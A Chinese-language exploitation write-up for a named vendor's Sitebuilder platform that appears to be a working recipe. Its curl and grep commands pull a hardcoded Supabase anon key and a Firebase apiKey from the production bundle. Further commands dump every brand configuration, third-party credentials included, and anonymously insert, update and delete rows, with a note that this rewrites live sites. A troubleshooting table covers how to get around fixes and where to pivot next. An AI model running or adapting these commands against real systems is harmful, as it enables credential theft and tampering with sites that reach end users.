# VirtualSoft Sitebuilder 硬编码 Supabase anon key → shared_config 匿名读写（RLS 缺省）

## 结论
Sitebuilder 是全部白标站点（32 个配置槽）唯一的内容配置源，前端直接用 **anon key** 读写
`shared_config`，服务端无鉴权、表上无任何 RLS 策略。匿名者既能**批量导出**全部品牌配置，
也能 **INSERT / UPDATE / DELETE** 篡改 `main-<partnerId>` 行，经 sitebuilder 发布流程落到线上站点。

## 前置条件
1. `https://code-compiled.virtualsoft.tech` 桶可匿名读（同引擎另一条：GCS ListBucket 未关，kb 1528）。
2. 从 sitebuilder 前端 bundle 抠出 Supabase URL + anon JWT（见步骤 0）。不需要注册、不需要登录、
   不需要 Cookie/x-token/签名。

## 步骤 0 — 拿数据面地址与 key
```bash
# 0.1 入口页（200，引用生产构建包）
curl -sS --noproxy '*' -D - 'https://code-compiled.virtualsoft.tech/sitebuilder/index.html'
# 响应里形如：
#   <script src="https://codecompiled-21622.kxcdn.com/sitebuilder/assets/index.<hash>.js">

# 0.2 拉 bundle（约 2.1MB），抠凭据
curl -sS --noproxy '*' -o sb.js \
  'https://codecompiled-21622.kxcdn.com/sitebuilder/assets/index.<hash>.js'
grep -oE 'https://[a-z0-9]{15,}\.supabase\.co' sb.js | sort -u
grep -oE 'eyJ[A-Za-z0-9_.-]{100,}' sb.js | sort -u      # anon JWT，payload 内 "role":"anon"
grep -oE 'AIza[0-9A-Za-z_-]{35}' sb.js                  # Firebase apiKey（旁路，可选）
grep -oE '"projectId":"[^"]+"' sb.js                    # Firebase projectId
```
本例取到（值已脱敏，复现时从 bundle 现取）：
- `SUPABASE_URL=https://<project-ref>.supabase.co`
- `ANON=<REDACTED>`（HS256 JWT，`"role":"anon"`，有效期至 2035）
- Firebase `projectId=<REDACTED>`、`apiKey=<REDACTED>`

以下所有请求头固定为：
```
apikey: <ANON>
Authorization: Bearer <ANON>
```

## 步骤 1 — 一发定性：匿名列举全部站点配置槽
```bash
curl -sS --noproxy '*' -G 'https://<project-ref>.supabase.co/rest/v1/shared_config' \
  --data-urlencode 'select=id,name,updated_at' --data-urlencode 'limit=100' \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON"
```
判据：`200` + JSON 数组，`name` 形如 `main-0` … `main-31`（本例 33 行）。
数组里出现他人留下的 `<vendor>probe` 行，说明写入面早已被匿名使用。

## 步骤 2 — 整份导出单个品牌配置
```bash
curl -sS --noproxy '*' -G 'https://<project-ref>.supabase.co/rest/v1/shared_config' \
  --data-urlencode 'select=*' --data-urlencode 'name=eq.main-<partnerId>' \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON" -o brand.json
ls -l brand.json     # 实测量级：3.9MB / 9.3MB / 15.6MB / 16.2MB / 64.5MB 每品牌
```
判据：`200`，`data.name` 是品牌名。内容包含：
- `cmsApi`（例 `https://partnerapi.virtualsoft.tech/Cmsapi/Cms`）、`geoApi`
- 第三方集成（altenar 体育、piesocket `ws api_key`、支付通道）
- 完整首页 / 菜单 / 表单 / 促销文案
→ 这本身就是一份品牌矩阵 + 市场国家 + 支付表单 + 第三方凭据清单。

`main-<partnerId>` 与品牌对应关系可直接从每行 `data.name` 建立，无需额外枚举。

## 步骤 3 — 写权限三连（务必用自建探针行，测完删除）
```bash
PROBE="probe-$(date +%s)"

# 3.1 INSERT
curl -sS --noproxy '*' -X POST 'https://<project-ref>.supabase.co/rest/v1/shared_config' \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  -H 'Content-Type: application/json' -H 'Prefer: return=representation' \
  -d "{\"name\":\"$PROBE\",\"data\":{\"probe\":\"stage-1\"}}"
# 判据：201 + [{"id":"<uuid>","name":"<probe>","data":{...}}]

# 3.2 UPDATE（真实攻击面：把 name 换成 main-<partnerId> 即篡改该品牌配置）
curl -sS --noproxy '*' -X PATCH \
  "https://<project-ref>.supabase.co/rest/v1/shared_config?name=eq.$PROBE" \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  -H 'Content-Type: application/json' -H 'Prefer: return=representation' \
  -d '{"data":{"probe":"stage-2"}}'
# 判据：200，返回体 data.probe == "stage-2"

# 3.3 DELETE + 复核
curl -sS --noproxy '*' -X DELETE \
  "https://<project-ref>.supabase.co/rest/v1/shared_config?name=eq.$PROBE" \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON"
curl -sS --noproxy '*' -G 'https://<project-ref>.supabase.co/rest/v1/shared_config' \
  --data-urlencode 'select=id,name' --data-urlencode "name=eq.$PROBE" \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON"
# 判据：DELETE 200（返回被删行）；复核返回 []
```

## 旁路面（同项目顺手探）
```bash
# config_logs 匿名可读（本例当前为空）
curl -sS --noproxy '*' 'https://<project-ref>.supabase.co/rest/v1/config_logs?select=*&limit=5' \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON"
# storage 桶列表（本例 []）
curl -sS --noproxy '*' 'https://<project-ref>.supabase.co/storage/v1/bucket' \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON"
```

## 失败时的常见原因
| 现象 | 原因 / 处置 |
| --- | --- |
| 桶根 403 AccessDenied | ListBucket 已关；改用已知路径直取 /sitebuilder/index.html，hash 从 HTML 里取 |
| bundle 里 grep 不到 supabase.co | 构建换了 hash 或做了分片；grep -rl 'eyJ' assets/ 全量扫，或看 index.html 里 preload 的 chunk |
| 状态码/体积明显异常 | 走了本机 mitm 代理；一律 --noproxy '*' |
| 401 | key 截断或过期；重新从 bundle 取完整 JWT |
| 404 + 42P01 | 表不存在（users/agents/partners/sites 在本项目均不存在），只打 shared_config / config_logs |
| 列表 200 但返回 [] | RLS 已开启或策略改成仅 service_role；转入前端硬编码 key 的其他表/桶面 |

## 影响面
- 32 个白标品牌配置的**全量匿名导出**（合计 122MB+），含第三方集成地址与 piesocket key。
- 对 `main-<partnerId>` 的 **UPDATE** 相当于直接改写线上站点页面结构/脚本组件；sitebuilder 发布后
  落到用户浏览器，与追责链上「站点配置被植入外发 beacon」属同一条发布链。